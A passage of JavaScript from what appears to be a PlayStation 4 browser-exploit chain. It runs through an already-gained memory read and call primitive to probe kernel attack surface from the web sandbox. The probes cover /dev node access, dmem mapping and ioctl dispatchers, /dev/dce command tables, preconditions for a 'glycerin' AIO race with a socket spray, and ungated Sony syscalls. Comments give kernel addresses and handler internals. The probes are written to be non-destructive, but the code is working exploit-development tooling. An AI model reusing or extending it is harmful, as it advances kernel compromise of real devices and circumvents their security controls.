                    d_mmap        0xffffffffca90d510
                    d_mmap_single 0xffffffffca90d7a0

   dmem_mmap_single is the one worth asking about. It reads the map offset
   straight out of userland and only checks that it is non-negative and that
   offset + size does not overflow 0x5000000000, then builds a vm_object over
   that dmem range in kern_dmem.c. It never asks whose range it is. So if a
   web process may open /dev/dmem0 and map it, opening the node is the entire
   gate -- d_open only tests credential bits.

   Nothing is written here. Each trial is a single read-only page that is
   unmapped again, and the node's own errno is reported if it will not open. */

const MEMDEV = ["/dev/dipsw", "/dev/random", "/dev/urandom", "/dev/dce", "/dev/rng"];

/* A plain census of the short /dev list, so the log says for every node
   whether it opens rather than only naming the ones that do. */
function probeOpenErrs() {
  const out = [];
  for (let i = 0; i < MEMDEV.length; i++) {
    const fd = sc(S.open, cstr(MEMDEV[i]).at, 0).i32;
    if (fd >= 0) { out.push(MEMDEV[i] + "=ok"); sc(S.close, fd); }
    else out.push(MEMDEV[i] + "=e" + host().errno());
  }
  say("probe open   " + out.join(" "));
}

function probeDmemMap(dev) {
  /* O_RDONLY can still be mmap'd PROT_READ, and the question is whether the
     range is reachable, not whether it is writable. */
  const fd = sc(S.open, cstr(dev).at, 0).i32;
  if (fd < 0) { say("probe dmem   " + dev + " open=e" + host().errno()); return; }
  const offs = [0, 0x1000, 0x100000];
  const parts = [];
  const MUNMAP = 73;                    /* not in S: must not become a blocker */
  for (let i = 0; i < offs.length; i++) {
    const o = offs[i];
    /* MAP_SHARED reaches d_mmap_single; the last mmap argument is the offset
       the handler bounds-checks. */
    const m = sc(S.mmap, 0, 0x1000, 1, 1, fd, o);
    const bad = (m.lo >>> 0) === 0xffffffff && (m.hi >>> 0) === 0xffffffff;
    const mapped = !bad && !((m.lo >>> 0) === 0 && (m.hi >>> 0) === 0);
    const off = "o" + o.toString(16);
    if (!mapped) { parts.push(off + "=e" + host().errno()); continue; }
    /* An mmap that hands back an address but faults on first load is not a
       window, so read the page back through the exploit's own primitive. */
    let hex;
    try { hex = hxAt(v(m.lo, m.hi), 8); } catch (e) { hex = "fault"; }
    parts.push(off + "=ok[" + hex + "]");
    const st = stubFor(MUNMAP);
    if (st) { try { host().callAddr(st, [v(m.lo, m.hi), 0x1000]); } catch (e) {} }
  }
  say("probe dmem   " + dev + " " + parts.join(" "));
  sc(S.close, fd);
}

/* ---------------------------------- device-name reachability (p11)

   The p10 answer was that dmem0 will not give a web process a mapping, so the
   memory-device door is shut. Before giving up on devices entirely it is worth
   knowing *how* the sandbox closes that door: a name that is absent from /dev
   (ENOENT) is a devfs ruleset hiding it, while a name that is present but
   refuses (EPERM) is the driver itself saying no.

   That distinction decides whether the one driver left in 14.04 that still has
   the afterglow shape -- auditpipe, whose d_close frees the per-open softc
   that d_kqfilter stashed in kn_hook -- is even worth chasing.

   Zero risk: O_RDONLY open, immediate close, errno reported. Nothing is read,
   mapped, ioctl'd or registered. A node that does not exist answers ENOENT. */
const CANDIDATES = [
  "/dev/auditpipe", "/dev/audit", "/dev/bpf", "/dev/bpf0",
  "/dev/tty", "/dev/ptmx", "/dev/console", "/dev/null", "/dev/zero",
  "/dev/fd/0", "/dev/stdin", "/dev/apm", "/dev/apm0", "/dev/apmctl",
  "/dev/dce", "/dev/dmem0", "/dev/rng", "/dev/dipsw",
];

/* ------------------------------- glycerin (p13)

   CumHen ships a 14.04 chain called "glycerin". Its very first act is

       open("/dev/dce", O_RDWR)

   Every device probe we shipped before this one opened with O_RDONLY only,
   so a devfs rule that distinguishes read from write would never have shown
   up. This probe repeats glycerin's exact first step for all four open modes
   and reports each errno separately. Nothing is raced, nothing is sprayed
   for real: every descriptor is closed again, and the only setsockopt is the
   same harmless preflight the exploit itself does before spending anything.

   It also reports whether libkernel actually exports the AIO numbers the
   glycerin race needs (669 submit, 662 delete, 664 poll). Without those the
   race cannot even be attempted, whatever /dev/dce answers.

   A successful rw=ok here is the only thing standing between us and a real
   glycerin run, so this is the one fact worth spending a boot on. */

const GLY = { aio_submit_cmd: 669, aio_multi_delete: 662, aio_multi_poll: 664 };

/* Resolve one syscall number on demand, using the same stub shape the seed
   pass looks for. Kept separate so a missing AIO stub is reported, not
   treated as a fatal blocker the way a missing S entry would be. */
function seedOne(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  const base = c.libkernelBase;
  if (!base) return null;
  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (n !== num) continue;
    STATE.stubs[num] = base.add32(o);
    return STATE.stubs[num];
  }
  return null;
}

function probeGlycerin() {
  const out = { dce: "?", dmem: "?", stubs: "?", socks: 0, setopt: "?" };
  const modes = [["rd", 0], ["wr", 1], ["rw", 2], ["rw+nb", 6]];

  /* 1. /dev/dce across every access mode. */
  const dcePath = cstr("/dev/dce");
  const dceParts = [];
  let dceRwOk = false;
  for (let i = 0; i < modes.length; i++) {
    const fd = sc(S.open, dcePath.at, modes[i][1]).i32;
    if (fd >= 0) {
      dceParts.push(modes[i][0] + "=ok");
      if (modes[i][1] === 2) dceRwOk = true;
      sc(S.close, fd);
    } else {
      dceParts.push(modes[i][0] + "=e" + host().errno());
    }
  }
  out.dce = dceParts.join(" ");
  say("probe glyc   dce " + out.dce);

  /* 2. /dev/dmem0, same matrix, as a control: if one memory node opens
        read-write and the other does not, the difference is per-node. */
  const dmemPath = cstr("/dev/dmem0");
  const dmemParts = [];
  for (let i = 0; i < modes.length; i++) {
    const fd = sc(S.open, dmemPath.at, modes[i][1]).i32;
    if (fd >= 0) { dmemParts.push(modes[i][0] + "=ok"); sc(S.close, fd); }
    else dmemParts.push(modes[i][0] + "=e" + host().errno());
  }
  out.dmem = dmemParts.join(" ");
  say("probe glyc   dmem0 " + out.dmem);

  /* 3. Stubs the glycerin race needs. */
  const need = [
    ["submit669", GLY.aio_submit_cmd],
    ["delete662", GLY.aio_multi_delete],
    ["poll664", GLY.aio_multi_poll],
    ["socket97", S.socket],
    ["setopt105", S.setsockopt],
  ];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!seedOne(need[i][1])) miss.push(need[i][0]);
  out.stubs = miss.length ? ("missing " + miss.join(",")) : "all resolved";
  say("probe glyc   stubs " + out.stubs);

  /* 4. Socket pool and the IP_OPTIONS(17,128) preflight, exactly as the
        exploit does them, then close everything. This allocates and frees a
        104-byte option per socket and leaves no state behind. */
  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.socks = socks.length;
  if (socks.length && stubFor(S.setsockopt)) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const sa = alloc(16);
    sa.u8[0] = 16; sa.u8[1] = 2; sa.u8[2] = 0x04; sa.u8[3] = 0xD2;
    sa.u8[4] = 0x0a; sa.u8[5] = 0; sa.u8[6] = 0; sa.u8[7] = 1;
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, sa.at);
    req.dv.setUint32(16, 16, true);
    req.dv.setUint32(20, 0, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const rv = sc(S.setsockopt, socks[0], 17, 128, req.at, 40).i32;
    out.setopt = "rv=" + rv + " errno=" + host().errno();
  }
  say("probe glyc   socks=" + out.socks + " setopt " + out.setopt);
  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);

  /* 5. The verdict, in one line. */
  out.verdict = dceRwOk
    ? "dce O_RDWR OPENS -- glycerin vector is live, build the race"
    : "dce O_RDWR refused -- glycerin is blocked at the same devfs wall as Bonk";
  say("probe glyc   verdict " + out.verdict);
  return out;
}

/* ---------------------------------- /dev/dce ioctl surface (p14)

   The glycerin race is dead because dce's read/write are the generic ENODEV
   stub, so a submitted AIO never completes and delete can never free it.
   But dce is NOT a stub device: its cdevsw carries a real d_ioctl
   (0xffffffffcab956a0) that dispatches to about a dozen handlers. The whole
   hardware corpus has zero ioctl calls in it -- this surface has never been
   touched once.

   Every command is fired here with a fresh zeroed 64-byte buffer and the
   return code logged. The credential-gated commands reject at the cred test
   before they ever read the buffer, so they are the safest of the set. The
   ungated ones (0x80088209 -> kern_event knote code, and the caba3eb0 family)
   are the real question: if 0x80088209 creates a knote, the kevent/knote UAF
   that Peabl guessed at may actually be reachable through ioctl even though
   d_kqfilter answers EINVAL for every filter.

   Nothing is written outside our own buffer, nothing is freed, the fd is
   closed again. Safe to re-run. A command that panics the console is the
   answer to "is this handler unsafe" -- that is the point of the probe. */
const DCE_IOCTL = [
  [0,                    "ctrl0"],     /* baseline: invalid command */
  [0x80088209,           "knote"],     /* UNGATED -> ca76f170 kern_event (hardcoded 0) */
  [0xc0488204,           "c3eb0a"],    /* UNGATED -> caba3eb0, needs data[0]^0xa5a5<=1 */
  [0xc0308203,           "c3eb0b"],    /* UNGATED -> caba3eb0 -> caba57e0 flip table */
  [0xc0308206,           "c3eb0c"],    /* UNGATED -> caba3eb0 submit */
  [0xc0308207,           "c3eb0d"],    /* UNGATED -> caba3eb0 submit */
  [0xc0308200,           "c3eb0e"],    /* -> caba3eb0, no match -> EINVAL */
  [0xc03081ff,           "c3eb0f"],    /* -> caba3eb0, no match -> EINVAL */
  [0xc004820a,           "c3eb10"],    /* -> caba3eb0, no match -> EINVAL */
  [0xc0048209,           "c3eb11"],    /* -> caba3eb0, no match -> EINVAL */
  [0x80288208,           "c5ab9"],     /* -> cab95ab9 */
  [0xc004820d,           "g_b6b0"],    /* cred -> cab9b6b0 */
  [0xc0188213,           "g_2b10"],    /* cred -> caba2b10 */
  [0xc020820e,           "g_c120"],    /* cred -> cab9c120 */
  [0xc020820f,           "g_b960"],    /* cred -> cab9b960 */
  [0xc0a8820c,           "c58fa"],     /* -> cab958fa (cred inside) */
  [0xc0588212,           "c591f"],     /* -> cab9591f, context table (p15: clean) */
  [0x40808214,           "g_37d0"],    /* cred -> caba37d0 */
  [0x8de88211,           "g_2f20"],    /* cred -> caba2f20 */
];

function probeDceIoctl() {
  const fd = sc(S.open, cstr("/dev/dce").at, 2).i32;
  if (fd < 0) { say("probe dioctl dce O_RDWR failed e" + host().errno()); return; }
  say("probe dioctl dce O_RDWR fd=" + fd + " cmds=" + DCE_IOCTL.length);
  const parts = [];
  for (let i = 0; i < DCE_IOCTL.length; i++) {
    const cmd = DCE_IOCTL[i][0], name = DCE_IOCTL[i][1];
    const buf = alloc(64); buf.u8.fill(0);
    let rv;
    try { rv = sc(S.ioctl, fd, cmd, buf.at).i32; }
    catch (e) { parts.push(name + "=threw"); continue; }
    if (rv === -1) parts.push(name + "=e" + host().errno());
    else parts.push(name + "=0x" + (rv >>> 0).toString(16));
  }
  sc(S.close, fd);
  say("probe dioctl " + parts.join(" "));
  return parts.join(" ");
}

/* ---------------------------------- /dev/dce ioctl: context lifecycle (p15)

   p14 fired every command with an all-zero buffer, so the one dispatcher
   branch that actually reads the buffer -- 0xc0588212 -- rejected every call
   at its own validation test. p15 sends a SHAPED buffer instead:

        [0x00] u32  mode   0 = create, 1 = destroy, 2 = query
        [0x04] u32  id     1..0xff, must be a multiple of 0x10
        [0x08] u64  out    create writes a handle here
        [0x10] u64  out    create writes a second handle here

   Kernel: d_ioctl 0xc0588212 -> 0xffffffffcab9591f (ungated, no cred call)

        id = data[4]
        if (id > 0xff || (id & 0xf0) == 0) return EINVAL     <- p14 died here
        mode 0: kmalloc(0x630) + kmalloc(0x18), link into td+0x70,
                caba3510(td, &ctx[0x10], &ctx[0x18], &ctx[0xc])
        mode 1: unlink from td+0x70, caba1f50(ctx[0xc], td[0x80]),
                kfree(ctx[0x620]) then kfree(ctx)
        mode 2: read ctx->ring[sub->[8]], advance mod sub->[0], copy 3 qwords
                back into data[8..0x18]

   Order is deliberate. The two no-node calls run first and must answer
   EINVAL: that proves the handler reached our buffer and the list is empty.
   Only then is a single create issued, and every step is logged before it is
   sent, so if create sleeps (caba3510 can wait up to 100 ticks) the last log
   line names it. Nothing outside our own 64-byte buffer is written; every
   object we create is destroyed again; safe to re-run. */
function probeDceCtx() {
  const fd = sc(S.open, cstr("/dev/dce").at, 2).i32;
  if (fd < 0) { say("probe dcectx dce O_RDWR failed e" + host().errno()); return null; }

  const CMD = 0xc0588212;
  const parts = [];
  let created = null;

  /* mode/id in, {ret, buf} out; ret is "e<errno>" or "0x<value>" */
  function fire(tag, mode, id) {
    const buf = alloc(64);
    buf.u8.fill(0);
    buf.dv.setUint32(0, mode >>> 0, true);
    buf.dv.setUint32(4, id >>> 0, true);
    let rv;
    try { rv = sc(S.ioctl, fd, CMD, buf.at).i32; }
    catch (e) { parts.push(tag + "=threw"); return null; }
    if (rv === -1) { parts.push(tag + "=e" + host().errno()); return null; }
    parts.push(tag + "=0x" + (rv >>> 0).toString(16));
    return buf;
  }

  say("probe dcectx dce fd=" + fd + " cmd=0xc0588212 (shaped buffer)");

  /* --- baseline: handler must read the buffer and answer EINVAL --------- */
  fire("q0", 2, 0x10);   /* query an id that does not exist        -> EINVAL */
  fire("d0", 1, 0x10);   /* destroy an id that does not exist      -> EINVAL */
  fire("bi", 0, 0x00);   /* create with id 0  -> fails (id & 0xf0) -> EINVAL */
  fire("bm", 9, 0x10);   /* unknown mode      -> falls to default  -> EINVAL */

  const sane = (parts[0] === "q0=e22" && parts[1] === "d0=e22");
  if (!sane) {
    sc(S.close, fd);
    parts.push("skip=baseline");
    say("probe dcectx " + parts.join(" "));
    return parts;
  }

  /* --- one create, then the whole lifecycle on that single id ---------- */
  say("probe dcectx create mode=0 id=0x10 (may block up to 100 ticks)");
  const c = fire("new", 0, 0x10);
  if (c) {
    created = true;
    const q = [];
    for (let off = 8; off <= 0x14; off += 4) q.push((c.dv.getUint32(off, true) >>> 0).toString(16));
    parts.push("out=" + q.join(":"));
    fire("dup", 0, 0x10);   /* second create, same id   -> EBUSY */
    fire("q1",  2, 0x10);   /* query the live context   -> 0 */
    fire("d1",  1, 0x10);   /* destroy it               -> 0 */
    fire("d2",  1, 0x10);   /* destroy again            -> EINVAL, no double free */
    fire("r1",  0, 0x10);   /* re-create the same id    -> 0 */
    fire("d3",  1, 0x10);   /* clean up                 -> 0 */
  }

  sc(S.close, fd);
  parts.push("created=" + (created ? "y" : "n"));
  say("probe dcectx " + parts.join(" "));
  return parts;
}

/* ------------------------------ /dev/dce flip dispatcher census (p16)

   p14 and p15 fired the NEGATED ioctl numbers at this branch, so it always
   answered EINVAL. The kernel adds its constant to the command it is handed:

        0xffffffff3fcf7dfd + cmd  ->  index 0..4, then bit-test 0x19

   so the command that reaches the handler is the POSITIVE value, not the
   constant. 0xc0308203 resolves to index 0 and lands in caba3eb0, which
   forwards to 0xffffffffcaba57e0 -- a 38-entry sub-command dispatcher
   selected by the low dword of the ioctl buffer:

        sub = *(u32 *)data
        if (sub > 0x25) return EINVAL
        jmp  table[sub]                      -- 0xffffffffcaec1e5c

   There is no credential check anywhere on that path. p16 does nothing but
   walk the table: one ioctl per sub-command with a zeroed 64-byte payload,
   the index logged BEFORE the call so a hang names the culprit. Nothing is
   shaped, nothing is written outside our own buffer. Safe to re-run.

   It then fires the three sibling commands that share caba3eb0's submit
   body, with the 0xa5a5 magic their own validator demands:

        0xc0308206 / 0xc0308207 / 0xc0488204     data[0] ^ 0xa5a5 <= 1
*/
function probeFlipCensus() {
  const fd = sc(S.open, cstr("/dev/dce").at, 2).i32;
  if (fd < 0) { say("probe flip dce O_RDWR failed e" + host().errno()); return null; }

  const FLIP = 0xc0308203;
  const parts = [];

  function fire(tag, cmd, buf) {
    let rv;
    try { rv = sc(S.ioctl, fd, cmd, buf.at).i32; }
    catch (e) { parts.push(tag + "=threw"); return; }
    if (rv === -1) parts.push(tag + "=e" + host().errno());
    else parts.push(tag + "=0x" + (rv >>> 0).toString(16));
  }

  /* control: sub-command 0x26 is out of range, must answer EINVAL */
  {
    const b = alloc(64); b.u8.fill(0); b.dv.setUint32(0, 0x26, true);
    say("probe flip -> ctl 0x26");
    fire("ctl", FLIP, b);
  }

  /* census: one ioctl per sub-command, zeroed payload */
  for (let s = 0; s <= 0x25; s++) {
    const b = alloc(64); b.u8.fill(0); b.dv.setUint32(0, s, true);
    say("probe flip -> 0x" + s.toString(16).padStart(2, "0"));
    fire("s" + s.toString(16).padStart(2, "0"), FLIP, b);
  }

  /* the three sibling submit commands, each with its own magic */
  const sib = [[0xc0308206, "c206"], [0xc0308207, "c207"], [0xc0488204, "c204"]];
  for (let i = 0; i < sib.length; i++) {
    const b = alloc(0x1200); b.u8.fill(0);
    b.dv.setUint16(0, 0xa5a5, true);
    say("probe flip -> " + sib[i][1] + " magic=0xa5a5");
    fire(sib[i][1], sib[i][0], b);
  }

  sc(S.close, fd);
  say("probe flip " + parts.join(" "));
  return parts;
}

/* ------------------------------- /dev/dmem0 ioctl reachability (p18)

   dmem's d_ioctl (0xffffffffca90c320) checks only gate1 (0x3b36f0) and
   gate2 (0x3b3730) plus a device-index/gate4 test at 0x2843c3. It does NOT
   check gate3 (0x3b35c0) -- the exact predicate that makes dmem mmap return
   EPERM (1) on this console. So if the device-index test passes for
   /dev/dmem0, the whole dmem command dispatch is reachable from the browser
   even though mmap is refused. One of those commands (0xc0408013 ->
   0x377f90) creates a mapping and itself has no credential check.

   This probe answers only "is the dispatch reachable". It fires an unknown
   command and three query commands, all with a zeroed 64-byte buffer, so
   every one fails its own argument validation and returns before it can
   allocate, map or free anything. Nothing is shaped, nothing is written
   outside our buffer, the fd is closed again. Safe to re-run.

   The baseline errno is the whole result:
     e25 ENOTTY -> devfs never called d_ioctl
     e1  EPERM  -> d_ioctl ran but the device-index/gate4 test refused us
     e22 EINVAL -> d_ioctl ran AND passed -> full dispatch is reachable */
const DMEM_IOCTL = [
  [0xdeadbeef, "bad"],     /* baseline: unknown command                */
  [0x80108002, "q2"],      /* -> 0x278320 region/vm_map lookup         */
  [0x80108015, "q15"],     /* same path                                */
  [0x80108017, "q17"],     /* -> 0x3781d0, addr 0 -> lookup miss       */
];

function probeDmemIoctl() {
  const fd = sc(S.open, cstr("/dev/dmem0").at, 2).i32;
  if (fd < 0) { say("probe dmioctl dmem0 O_RDWR failed e" + host().errno()); return; }
  const parts = [];
  for (let i = 0; i < DMEM_IOCTL.length; i++) {
    const cmd = DMEM_IOCTL[i][0], name = DMEM_IOCTL[i][1];
    const buf = alloc(64); buf.u8.fill(0);
    let rv;
    try { rv = sc(S.ioctl, fd, cmd, buf.at).i32; }
    catch (e) { parts.push(name + "=threw"); continue; }
    if (rv === -1) parts.push(name + "=e" + host().errno());
    else parts.push(name + "=0x" + (rv >>> 0).toString(16));
  }
  sc(S.close, fd);
  say("probe dmioctl dmem0 " + parts.join(" "));
  return parts;
}

/* ------------------------------- /dev/dmem0 region bounds (p38)

   p35 proved the dmem command dispatch is reachable from the sandbox
   (bad=e22) even though dmem mmap is still refused with EPERM by gate3
   (0x3b35c0). Every command audited since then is self-scoped to the
   caller's own dmem object and takes no attacker-controlled length. The
   last one, 0x80188008, is now resolved statically end to end:

     0x284544  handler
       offset = data[0]     qword, 16 KB aligned
       size   = data[8]     qword, 16 KB aligned, >= 0
       region = data[0x10]  dword, <= 2
       require offset + size <= 0xfc00000000
       require ((0xfffffff000000000 + offset) >> 0x22) <= 0x3a
       call [[0x1a5a170] + 0x30](region + 1, offset, size)

   The second bound only passes for offset >= 0x1000000000, so `offset` is
   a dmem *virtual* address inside the aperture [0x1000000000,
   0xfc00000000). The vtable global holds 0xffffffffcc144220; slot +0x30 is
   0xffffffffcab5f480, a tail jump to 0x4d0ac0:

     0x4d0ac0(idx, addr, len):
       if (idx > 3) return EINVAL
       start = addr >> 12
       end   = ((addr + len) >> 12) - 1        (0 when len == 0)
       lock ; tableA[idx] = start ; tableB[idx] = end ; unlock
       return 0

   and slot +0x38 (0xffffffffcab5f490 = 0x4d7490) is the matching reader:

     0x4d7490(idx, out):
       out[0] = tableA[idx] << 12                       (start VA)
       out[1] = (tableB[idx] - tableA[idx]) << 12 + 0x1000   (length)

   Both slots touch the same two globals (0x23d45b0 / 0x23d45d0), so
   0x80188008 is a per-region bounds register and nothing more: no mapping,
   no copy, no page-table write, idx bounded 1..3. The four helper calls in
   the body are mutex lock/unlock pairs.

   Verdict: no primitive. But the register is global and we can write it, so
   this probe leaves it exactly as it found it:

     r3     region 3          -> EINVAL before the call
     va0    offset 0          -> EINVAL before the call
     algn   offset 0x1000     -> EINVAL before the call
     szal   size 0x1000       -> EINVAL before the call
     reg    query regions 0..2 via 0xc018800c (the real query command:
            jump-table entry 0 of 0xc018800c..f, which calls vt+0x38)
     wb     write the first *set* region back with its own (start, len)
     chk    re-query it to prove the value is unchanged

   Writing (start, len) through 0x80188008 recomputes exactly tableA = start
   >> 12 and tableB = ((start+len) >> 12) - 1, i.e. the values already there,
   so wb is a true no-op. If no region is set we skip the write entirely
   rather than create one. */
const DMEM_BOUNDS_CMD = 0xc018800c;   /* query: region -> start, length */
const DMEM_MAP_CMD    = 0x80188008;   /* set:   offset, size, region   */
const DMEM_NEG = [
  [0x2000000000, 0x4000, 3, "r3"],
  [0x0,          0x4000, 0, "va0"],
  [0x1000,       0x4000, 0, "algn"],
  [0x2000000000, 0x1000, 0, "szal"],
];

/* offsets can exceed 32 bits, so split every qword into two dwords instead
   of relying on the host write8 path. */
function dmBuf(off, size, region) {
  const b = alloc(64);
  b.u8.fill(0);
  b.dv.setUint32(0x00, (off % 0x100000000) >>> 0, true);
  b.dv.setUint32(0x04, Math.floor(off / 0x100000000) >>> 0, true);
  b.dv.setUint32(0x08, (size % 0x100000000) >>> 0, true);
  b.dv.setUint32(0x0c, Math.floor(size / 0x100000000) >>> 0, true);
  b.dv.setUint32(0x10, region >>> 0, true);
  return b;
}
function dmGet64(b, off) {
  return (b.dv.getUint32(off + 4, true) * 0x100000000) + b.dv.getUint32(off, true);
}

/* 0xc018800c: the handler reads the region index from data[0x10] and calls
   vt+0x38 with (idx, out_start = data, out_end = data+8). The reader stores
   start at [out_start] and length at [out_end], so the answers land at
   data[0] and data[8] -- NOT at 8 and 0x10. Buffer is IOCPARM_LEN = 24. */
function dmQuery(fd, region) {
  const b = dmBuf(0, 0, region);
  let rv;
  try { rv = sc(S.ioctl, fd, DMEM_BOUNDS_CMD, b.at).i32; }
  catch (e) { return null; }
  if (rv === -1) return null;
  return [dmGet64(b, 0), dmGet64(b, 8)];
}

function probeDmemMapCmd() {
  const fd = sc(S.open, cstr("/dev/dmem0").at, 2).i32;
  if (fd < 0) { say("probe dmemmap dmem0 O_RDWR failed e" + host().errno()); return; }
  const parts = [];

  /* 1. the four validation negatives -- none of these reaches the vtable */
  for (let i = 0; i < DMEM_NEG.length; i++) {
    const off = DMEM_NEG[i][0], size = DMEM_NEG[i][1];
    const region = DMEM_NEG[i][2], name = DMEM_NEG[i][3];
    const buf = dmBuf(off, size, region);
    let rv;
    try { rv = sc(S.ioctl, fd, DMEM_MAP_CMD, buf.at).i32; }
    catch (e) { parts.push(name + "=threw"); continue; }
    parts.push(rv === -1 ? (name + "=e" + host().errno()) : (name + "=0x" + (rv >>> 0).toString(16)));
  }
  say("probe dmemmap neg " + parts.join(" "));

  /* 2. read the current bounds of regions 0..2 */
  const bnd = [];
  for (let r = 0; r < 3; r++) bnd.push(dmQuery(fd, r));
  say("probe dmemmap reg " + bnd.map(function (x) {
    return x ? ("0x" + x[0].toString(16) + "+0x" + x[1].toString(16)) : "none";
  }).join(" "));

  /* 3. pick the first region that is actually set and whose bounds would
        pass 0x80188008's own validation, then write those bounds back */
  let idx = -1;
  for (let r = 0; r < 3; r++) {
    const x = bnd[r];
    if (!x) continue;
    if (x[0] >= 0x1000000000 && x[0] % 0x4000 === 0 &&
        x[1] > 0 && x[1] % 0x4000 === 0 &&
        x[0] + x[1] <= 0xfc00000000) { idx = r; break; }
  }
  let wb = "skip-unset";
  if (idx >= 0) {
    const buf = dmBuf(bnd[idx][0], bnd[idx][1], idx);
    let rv;
    try { rv = sc(S.ioctl, fd, DMEM_MAP_CMD, buf.at).i32; }
    catch (e) { rv = -1; }
    wb = (rv === -1) ? ("e" + host().errno()) : ("0x" + (rv >>> 0).toString(16));

    /* 4. re-query that region: it must be byte-identical to what we read */
    const after = dmQuery(fd, idx);
    if (!after) wb += " chk=none";
    else if (after[0] === bnd[idx][0] && after[1] === bnd[idx][1]) wb += " chk=same";
    else wb += " chk=CHANGED-0x" + after[0].toString(16) + "+0x" + after[1].toString(16);
    parts.push("reg" + idx + "=" + wb);
  } else {
    parts.push("wb=" + wb);
  }

  sc(S.close, fd);
  say("probe dmemmap dmem0 " + parts.join(" "));
  return parts;
}

function probeOpenCandidates() {
  const out = [];
  for (let i = 0; i < CANDIDATES.length; i++) {
    const fd = sc(S.open, cstr(CANDIDATES[i]).at, 0).i32;
    if (fd >= 0) { out.push(CANDIDATES[i].slice(5) + "=ok"); sc(S.close, fd); }
    else out.push(CANDIDATES[i].slice(5) + "=e" + host().errno());
  }
  say("probe openx  " + out.join(" "));
}

/* ---------------------------------- ungated Sony syscalls (p11)

   Every device this sandbox shows is a dead end, so the last surface left is
   the syscall table itself. Of the Sony range (500..679) exactly seventy five
   handlers have no priv_check and no credential-type test in their body. Four
   of those are worth a reachability answer on hardware, because each one
   returns or writes something a userland caller should not be able to see:

       547  query_memory_protection   copyout 0x18 bytes for an arbitrary VA
       572  virtual_query             walks the VM map for a caller VA
       624  get_vm_map_timestamp      leaks a kernel-side map counter
       653  blockpool_open            allocates a kernel softc, no gate

   All four are called here with zeroed arguments, which no handler can turn
   into an allocation, a mapping or a free: the only possible answers are an
   errno or a small number. Nothing is written anywhere but our own stack. A
   number with no libkernel_web stub is reported as absent rather than called,
   so this stays a pure read of the module. */
const UNGATED = [
  [547, "qmemprot", [0, 0, 0]],
  [572, "vmquery", [0, 0, 0]],
  [624, "vmtstamp", [0, 0, 0]],
  [653, "bpoolopen", [0, 0, 0]],
];

function probeUngated() {
  const cen = censusStubs();
  const parts = [];
  for (let i = 0; i < UNGATED.length; i++) {
    const nr = UNGATED[i][0], name = UNGATED[i][1], args = UNGATED[i][2];
    if (cen.found[nr] === undefined) { parts.push(name + "=nostub"); continue; }
    let r;
    try { r = sc(nr, args[0], args[1], args[2]); }
    catch (e) { parts.push(name + "=threw"); continue; }
    if (r.i32 === -1) parts.push(name + "=e" + host().errno());
    else parts.push(name + "=" + (r.i32 >>> 0).toString(16));
  }
  say("probe ungat  " + parts.join(" "));
}

/* ------------------------------------- Sony syscall surface (p8)

   apm_clone is gone and every /dev node this sandbox can see is a dead end,
   so the 14.04 port needs a non-device kernel bug. The likely hosts live in
   Sony's own syscall range -- jitshm, physhm, blockpool, dmem -- and the
   first question is not "is there a bug" but "which of these does this
   libkernel even expose". A number with no stub cannot be called at all.

   Zero risk: this only reads libkernel text looking for the same syscall
   stub shape the exploit already depends on. It fires nothing, patches
   nothing, allocates nothing. A stub present means the kernel carries the
   entry; absent means the number is not wired in this build. */
const SONY_NAMES = {
  532: "regmgr_call", 533: "jitshm_create", 534: "jitshm_alias",
  537: "evf_create", 547: "batch_map", 548: "osem_create",
  556: "namedobj_create", 571: "virtual_query", 585: "dmem_container",
  627: "mmap_dmem", 628: "physhm_open", 629: "physhm_unlink",
  653: "blockpool_open", 654: "blockpool_map", 655: "blockpool_unmap",
};

/* The full stub table measured offline from ps4_sprx\libkernel.sprx (the
   complete decrypted module, 302 hits / 298 distinct numbers). This is the
   superset: libkernel_web can only expose a subset of it. Comparing the
   runtime census against this list is what turns "here are some numbers" into
   "these are the stubs the browser does NOT have" -- which is the exact
   complement of the surface we must audit.

   Measured 2026-12-13: 298 numbers, stub bytes at file 0x4479..0x6ba0, i.e.
   text vaddr 0x479..0x2ba0, and FOUR of them are not on a 16-byte boundary
   (1 @0x49a, 59 @0x59d, 251 @0x479, 421 @0x5c4). A 16-byte-step scan misses
   exactly those four, which is why the census below steps one byte. */
const SUPERSET = [
  1,2,3,4,5,6,7,10,12,15,20,23,24,25,27,28,29,30,31,32,33,34,35,36,37,39,41,
  42,43,44,47,49,50,53,54,55,56,59,65,73,74,75,78,79,80,83,86,89,90,92,93,95,
  96,97,98,99,100,101,102,104,105,106,113,114,116,117,118,120,121,122,124,125,
  126,127,128,131,133,134,135,136,137,138,140,141,147,165,182,183,188,189,190,
  191,192,194,195,196,202,203,204,206,209,232,233,234,235,236,237,238,239,240,
  251,253,272,289,290,310,315,324,325,327,328,329,330,331,332,333,334,340,341,
  343,345,346,362,363,379,392,393,397,400,401,402,403,404,405,406,407,408,416,
  417,421,422,423,429,430,431,432,433,434,435,441,442,443,444,454,455,456,464,
  466,475,476,477,478,479,480,481,482,483,486,487,488,499,522,532,533,534,535,
  536,538,539,540,541,542,543,544,545,546,547,548,549,550,551,552,553,554,555,
  556,557,558,559,560,563,564,565,566,567,572,585,586,587,588,591,592,593,594,
  595,596,598,599,600,601,602,603,604,605,606,607,608,610,611,612,613,615,616,
  617,618,619,620,622,623,624,625,626,627,628,629,630,632,633,634,635,636,637,
  638,639,640,641,642,643,646,647,648,649,652,653,654,655,656,657,658,659,660,
  661,662,663,664,665,666,667,668,669,670,671,672,673,674,675,676,677
];

/* Compress a sorted list of numbers into "a-b,c,d-e" so a long list still fits
   on one television line. */
function compactRanges(nums) {
  const parts = [];
  let i = 0;
  while (i < nums.length) {
    let j = i;
